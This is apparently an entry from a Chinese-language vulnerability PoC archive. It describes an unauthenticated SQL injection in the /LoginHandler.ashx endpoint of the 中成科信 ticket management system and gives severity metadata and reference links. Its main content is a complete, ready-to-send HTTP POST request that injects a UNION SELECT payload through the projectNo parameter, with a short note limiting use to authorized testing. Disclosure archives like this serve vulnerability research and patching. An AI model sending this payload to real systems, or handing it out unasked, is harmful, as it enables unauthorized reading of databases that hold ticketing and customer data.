---
title: 中成科信票务管理系统 /LoginHandler.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: ''
product: 中成科信票务管理系统
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/5POfjWCTKI7MfDrSr4HDbH8A2Eid7-IQW9MgAlsCmpF2n-DsIdNu3MEt99RRWH1Qri0nEpiS3Yq6oZFwbMrFdPQE7vAzHE_6aJEjbkrYon3RcudwPWwo9XxZ1OGF
references:
- https://www.gm7.org/archives/58036
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FSeatMapHandler.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/32779
- https://cn-sec.com/archives/2877939.html
- https://cn-sec.com/archives/3073460.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FTicketManager.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2739173.html
- https://stemcellsclinical.com/vulnerability?page=2
---

# 中成科信票务管理系统 /LoginHandler.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5POfjWCTKI7MfDrSr4HDbH8A2Eid7-IQW9MgAlsCmpF2n-DsIdNu3MEt99RRWH1Qri0nEpiS3Yq6oZFwbMrFdPQE7vAzHE_6aJEjbkrYon3RcudwPWwo9XxZ1OGF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：中成科信票务管理系统
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

中成科信票务管理系统 /LoginHandler.ashx SQL 注入漏洞 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用SQL 注入漏洞获取数据库中的信息

## PoC

```http
POST /LoginHandler.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 113
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

Method=GetSeller&projectNo=1'union+select+1,concat(char(126),char(126),char(77),char(110),char(126),char(126))--+
```

独立文件：[`pocs/2026/2026_中成科信票务管理系统-loginhandler-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_中成科信票务管理系统-loginhandler-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.gm7.org/archives/58036
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FSeatMapHandler.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/32779
- https://cn-sec.com/archives/2877939.html
- https://cn-sec.com/archives/3073460.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%B8%AD%E6%88%90%E7%A7%91%E4%BF%A1%E7%A5%A8%E5%8A%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FTicketManager.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2739173.html
- https://stemcellsclinical.com/vulnerability?page=2
